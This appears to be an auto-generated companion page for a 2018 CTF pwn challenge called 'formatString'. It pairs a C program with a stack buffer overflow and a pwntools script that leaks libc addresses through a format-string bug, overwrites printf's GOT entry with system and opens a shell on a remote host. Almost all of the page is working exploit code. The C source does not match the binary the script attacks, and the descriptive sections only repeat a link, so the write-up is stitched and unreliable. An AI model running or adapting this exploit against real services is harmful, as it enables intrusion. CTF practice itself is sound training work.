# formatString

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-20E237B433C93857`
> Repository: susers/Writeups
> Original path: 2018/SUSCTF/Pwn/formatString/Writeup.md
> Source: https://github.com/susers/Writeups/blob/2b7977525e55889777895ac24b38ec87ca923d70/2018/SUSCTF/Pwn/formatString/Writeup.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `general`
**Platform:** 2018
**Difficulty:** 

## Description

from https://www.anquanke.com/post/id/85731 一摸一样没人出 = = source

## Concept

from https://www.anquanke.com/post/id/85731 一摸一样没人出 = = source

## Objective

Reproduce the documented solution for formatString and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Steps
- Steps (command 2)

## Tools

python, pwntools

## Phases

### analysis: Steps

from https://www.anquanke.com/post/id/85731 一摸一样没人出 = = source

```c
#include 
#include 
#include 

void vuln(){
 char buf[64];
 read(STDIN_FILENO,buf,128);
}

void getShell(){
 char *cmd="/bin/sh";
 system(cmd);
}

int main(int argc, char const *argv[])
{
 write(STDOUT_FILENO,"Welcome the Pwn World,follow me!\n",40);
 vuln();
 // getShell();
 return 0;
}
```

### analysis: Steps (command 2)

from https://www.anquanke.com/post/id/85731 一摸一样没人出 = = source

```python
from pwn import *
import time
import binascii
context.log_level = 'INFO'
exe = 'blind_pwn_printf'
r = remote('{target_ip}',9999)
# # dump stack
# for i in range(100):
# payload = '%%%d$p.TMP' % (i)
# r.sendline(payload)
# val = r.recvuntil('.TMP')
# print i*4, val.strip().ljust(10)
# r.recvrepeat(0.2)
def leak(addr):
    payload = "%8$s.TMP" + p32(addr)
    r.sendline(payload)
    print "leaking:", hex(addr)
    resp = r.recvuntil(".TMP")
    ret = resp[:-4:]
    print "ret:", binascii.hexlify(ret), len(ret)
    remain = r.recvrepeat(0.2)
    return ret
# # failed try
# d = DynELF(leak, 0x8048420)
# # dynamic_ptr = d.dynamic
# system_addr = d.lookup('system', 'libc')
# printf_addr = d.lookup('printf', 'libc')
# # dump .text segmentation
# start_addr = 0x8048420
# # leak(start_addr)
# text_seg = ''
# try:
# while True:
# ret = leak(start_addr)
# text_seg += ret
# start_addr += len(ret)
# if len(ret) == 0:
# start_addr += 1
# text_seg += 'x00'
# except Exception as e:
# print e
# finally:
# print '[+]', len(text_seg)
# with open('dump_bin', 'wb') as fout:
# fout.write(text_seg)
log.success('leaking printf_plt_code')
printf_plt_addr = 0x80483E0
printf_plt_code = leak(printf_plt_addr)
printf_got_plt_addr = u32(printf_plt_code[2:6])
log.success('printf_got_plt_addr: %08x' % (printf_got_plt_addr))
log.success('leaking printf_addr')
printf_addr = u32(leak(printf_got_plt_addr)[:4])
log.success('printf_addr: %08x' % (printf_addr))
libc_addr = printf_addr - 0x00049670
system_addr = libc_addr + 0x0003ada0
log.success('system_addr: %08x' % (system_addr))
log.success('test write...')
byte1 = system_addr & 0xff
byte2 = (system_addr & 0xffff00) >> 8
payload = '%' + str(byte1) + 'c' + '%14$hhn'
payload += '%' + str(byte2 - byte1) + 'c' +'%15$hn'
payload = payload.ljust(32, 'A')
print payload
print len(payload)
payload += p32(printf_got_plt_addr) + p32(printf_got_plt_addr + 1)
r.sendline(payload)
r.interactive()
```

## Source

- Repository: `susers/Writeups`
- Path: `2018/SUSCTF/Pwn/formatString/Writeup.md`
- Commit: `2b7977525e55889777895ac24b38ec87ca923d70`
- URL: https://github.com/susers/Writeups/blob/2b7977525e55889777895ac24b38ec87ca923d70/2018/SUSCTF/Pwn/formatString/Writeup.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
